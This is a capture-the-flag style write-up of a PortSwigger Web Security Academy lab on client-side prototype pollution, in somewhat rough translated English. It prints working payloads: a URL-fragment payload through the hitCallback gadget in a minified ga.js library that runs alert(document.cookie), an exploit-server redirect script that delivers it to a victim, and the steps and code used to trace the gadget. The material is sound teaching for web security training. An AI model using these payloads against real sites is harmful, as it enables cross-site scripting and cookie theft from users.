---
title: "Client-Side Prototype Pollution in Third-Party Libraries | PortSwigger"
description: >-
  Client-Side Prototype Pollution in Third-Party Libraries notes for PortSwigger
  Web Security Academy labs, including exploitation workflow, payload testing,
  Burp Suite validation, and remediation conte
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Client-Side Prototype Pollution in Third-Party Libraries

### Client-side Prototype Pollution in Third-party Libraries

#### Lab Context

This lab is vulnerable to a **DOM XSS via a client-side pollution prototype**. / The particularity here is that the vulnerable **gadget is located in a third-party JavaScript library**, whose code is **minified**, making manual analysis more complex.

The lab is inspired by real vulnerabilities highlighted by **PortSwigger Research**, notably in the article Widespread prototype pollution gadgets by **Gareth Heyes**.

Final objective:/ \*\* Run `alert(document.cookie)` in the victim's browser\*\*, using the provided exploit server.

### Recommended Approach: Automatic Attack with DOM Invader

#### DOM Invader Activation

1. Open the built-in browser to **Burp Suite**.

<figure><img src="../../.gitbook/assets/image (91).png" alt=""><figcaption></figcaption></figure>

* Check that the **DOM Invader** extension is active.

<figure><img src="../../.gitbook/assets/image (92).png" alt=""><figcaption></figcaption></figure>

Activer :

* **DOM Invader is ON**
* **Attack type : Prototype Pollution**

<figure><img src="../../.gitbook/assets/image (93).png" alt=""><figcaption></figcaption></figure>

#### Identification of the Vulnerable Source

* In the **DOM Invader** tab, a **source of prototype pollution** is automatically detected.
* DOM Invader indicates that pollution is possible via the \*\* URLfragment (`#`)\*\*, and not via conventional settings (`?`).

<figure><img src="../../.gitbook/assets/image (94).png" alt=""><figcaption></figcaption></figure>

#### Automatic Gadget Discovery

1. Launch **Scan for gadgets** from DOM Invader.

<figure><img src="../../.gitbook/assets/image (95).png" alt=""><figcaption></figcaption></figure>

An exploitable gadget is identified in a third-party library.

By clicking **Exploit**, DOM Invader confirms execution with a `alert(1)`.

<figure><img src="../../.gitbook/assets/image (97).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (96).png" alt=""><figcaption></figcaption></figure>

#### Payload Final (document.cookie)

Payload identified by DOM Invader:

```javascript
#constructor[prototype][hitCallback]=alert%28document.cookie%29
```

This payload triggers the alert containing cookies

<figure><img src="../../.gitbook/assets/image (98).png" alt=""><figcaption></figcaption></figure>

#### Delivery of Exploit to the Victim

The following code is sent with the **server operating**:

```javascript
<script>
    window.location.href = 'https://0aab001004b09f5780ab035a00c40034.web-security-academy.net/#constructor[prototype][hitCallback]=alert%28document.cookie%29';
</script>
```

When the victim loads the page, JavaScript is executed in its browser

### Manual Approach (detailed Analysis)

#### Conventional Pollution Attempts (failure)

The following payloads \*\* do not work\*\*:

```bash
/?__proto__[foo]=bar
/?__proto__.foo=bar
```

Result

```javascript
console.log({}.foo); // undefined
```

<figure><img src="../../.gitbook/assets/image (99).png" alt=""><figcaption></figcaption></figure>

#### Pollution via URL Fragment (success)

However, the pollution \*\* works with `#`\*\*:

```javascript
#__proto__[foo]=bar
#__proto__.foo=bar
```

This indicates that the vulnerable source consumes the URL fragment

<figure><img src="../../.gitbook/assets/image (100).png" alt="" width="563"><figcaption></figcaption></figure>

#### Third-party Library Analysis

* A large file is loaded:

/resources/js/ga.js

About 3000 lines, minified code.

* This file contains a callback called hitCallback, used without strict verification.

<figure><img src="../../.gitbook/assets/image (101).png" alt=""><figcaption></figcaption></figure>

### Manual Gadget Identification

#### Tracing Technique with `Object.defineProperty`

To find the properties read on `Object.prototype`, we inject:

```javascript
Object.defineProperty(Object.prototype, 'YOUR-PROPERTY', {
    get() {
        console.trace();
        return 'polluted';
    }
})
```

#### Stopping JavaScript Execution

<figure><img src="../../.gitbook/assets/image (102).png" alt=""><figcaption></figcaption></figure>

By intercepting the HTML response, we inject:

```javascript
<script>
    debugger;
</script>
```

<figure><img src="../../.gitbook/assets/image (103).png" alt=""><figcaption></figcaption></figure>

The browser stops on \*\*

<figure><img src="../../.gitbook/assets/image (104).png" alt=""><figcaption></figcaption></figure>

#### Test of Candidate Properties

Example with untapped property

```javascript
Object.defineProperty(Object.prototype, 'anonymizeIp', {
    get() {
        console.trace();
        return 'polluted';
    }
})
```

No interesting trace.

<figure><img src="../../.gitbook/assets/image (106).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (105).png" alt=""><figcaption></figcaption></figure>

#### Valid Gadget Discovery: `hitCallback`

```javascript
Object.defineProperty(Object.prototype, 'hitCallback', {
    get() {
        console.trace();
        return 'polluted';
    }
})
```

Outcome:

* `console.trace()` reveals a string of calls from `ga.js`
* The property is well **read and executed as function**

This behavior confirms that `hitCallback` is invoked as JavaScript callback

```javascript
console.trace() debugger eval code:3:17
    get debugger eval code:3
    get https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:19
    Vc https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:21
    j https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:19
    Fa https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:63
    b https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:19
    O https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:36
    push https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:33
    b https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:19
    <anonymous> https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:84
    Fe https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:84
    <anonymous> https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:84
    <anonymous> https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:84
    <anonymous> https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:84
```

<figure><img src="../../.gitbook/assets/image (107).png" alt=""><figcaption></figcaption></figure>

This behavior confirms that `hitCallback` is invoked as JavaScript callback

```javascript
Uncaught ReferenceError: polluted is not defined
    <anonymous> https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:21
```

<figure><img src="../../.gitbook/assets/image (108).png" alt=""><figcaption></figcaption></figure>

* The `hitCallback` gadget allows an arbitrary \*\* JavaScript execution\*\*, leading to a **DOM XSS**.

```javascript
Zc.prototype.stopPropagation = function () {
      throw 'aborted';
    };
    var Vc = function (a) {
      var b = this;
      this.fb = 0;
      var c = a.get(tc);
      this.Ua = function () {
        0 < b.fb &&
        c &&
        (b.fb--, b.fb || c())
      };
      this.Ja = function () {
        !b.fb &&
        c &&
        setTimeout(c, 10)
      };
      a.set(uc, b, !0)
    };
```

<figure><img src="../../.gitbook/assets/image (109).png" alt=""><figcaption></figcaption></figure>
